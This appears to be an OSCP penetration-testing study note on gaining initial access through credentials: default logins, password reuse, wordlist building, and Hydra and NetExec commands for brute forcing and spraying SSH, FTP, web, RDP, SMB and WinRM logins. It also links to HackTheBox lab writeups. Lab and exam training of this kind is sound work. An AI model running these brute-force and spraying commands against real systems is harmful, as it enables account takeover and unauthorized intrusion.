---
title: Credential attacks for initial access
description: Use default, guessed, sprayed, or discovered credentials to log in to
  a service
tags:
  - oscp
  - techniques
  - credentials
  - brute-force
  - initial-access
---

# Credential attacks for initial access

## When to use it

A service accepts a login and you have no code-execution path yet: SSH, FTP, SMB, RDP, WinRM, a web login, a database, or an admin panel. Credentials are often the shortest route in — try what is free (defaults, reuse, disclosures) before brute forcing anything.

## Method

1. Collect every username and secret the engagement already gave you: banners, source/config, dumps, `/etc/passwd`, SMB shares, Git history, uploaded files, profile pages.
2. Try default and well-known credentials for the exact product first.
3. Reuse discovered passwords across services and accounts (people repeat them).
4. Only then brute force or spray — targeted, rate-aware, and scoped.
5. Verify the login, confirm the identity, and record the working pair and where it works.

## Build the lists first

```bash
# usernames from what you found
cewl -d 2 -w words.txt http://<RHOST>/           # scrape site words into a wordlist
# combine known names into a userlist; keep found passwords in creds.txt
# common OSCP wordlists
/usr/share/wordlists/rockyou.txt
/usr/share/seclists/Usernames/top-usernames-shortlist.txt
/usr/share/seclists/Passwords/Default-Credentials/
```

Default creds: check the vendor docs, `admin:admin`, `admin:password`, the SecLists default-credentials set, and the product's shipped account. Search the [[OSCP/Reference/Credentials|credentials reference]] for cracking and hash handling.

## Brute force per service (Hydra)

```bash
# SSH
hydra -L users.txt -P rockyou.txt ssh://<RHOST> -t 4
# FTP
hydra -L users.txt -P rockyou.txt ftp://<RHOST>
# HTTP POST form (adjust fields and the failure string after :)
hydra -l admin -P rockyou.txt <RHOST> http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"
# HTTP basic auth
hydra -L users.txt -P rockyou.txt <RHOST> http-get /admin/
# RDP (slow; keep it small)
hydra -L users.txt -P pass.txt rdp://<RHOST>
```

## Spray and verify over SMB/WinRM (NetExec)

```bash
nxc smb <RHOST> -u users.txt -p 'Season2026!' --continue-on-success   # spray one password across users
nxc smb <RHOST> -u user -p pass --shares                               # verify + list shares
nxc winrm <RHOST> -u user -p pass                                      # confirms a shell path (evil-winrm)
nxc ssh <RHOST> -u users.txt -p pass.txt                              # SSH spray/validate
```

For AD specifically, validate names with `kerbrute` and avoid lockouts — see the [[OSCP/Reference/Credentials|credentials reference]] and the [[OSCP/06-Active-Directory/README|AD section]].

| Signal                                            | First move                                               |
|---------------------------------------------------|----------------------------------------------------------|
| Named product with a shipped account              | Try documented default credentials                       |
| A password recovered anywhere (config, DB, crack) | Reuse it across every user and service                   |
| Many valid usernames, one service                 | Spray one likely password, `--continue-on-success`       |
| One known user, login allows retries              | Targeted brute force with a focused list                 |
| Account-lockout policy present                    | Spray slowly, one password per round; do not brute force |

## HTB examples

- [[Writeups/HTB-Machines/CCTV-Writeup|CCTV]]: default credentials opened the app before the CVE chain.
- [[Writeups/HTB-Machines/UnderPass|UnderPass]]: default/known service credentials provided the foothold.
- [[Writeups/HTB-Machines/Puppy|Puppy]]: credential reuse/spraying advanced access across the domain.
- [[Writeups/HTB-Machines/Checkpoint-Writeup|Checkpoint]]: discovered credentials were reused to reach the next identity.

## Stop conditions

Note the lockout policy before any automated guessing. State the service, the username source, the working credential, and where it is valid. A password that works on one service is a hypothesis to test everywhere, not a dead end.

Next: for shells use the [[OSCP/Reference/Shells|shells reference]]; hashes and cracking live in the [[OSCP/Reference/Credentials|credentials reference]].
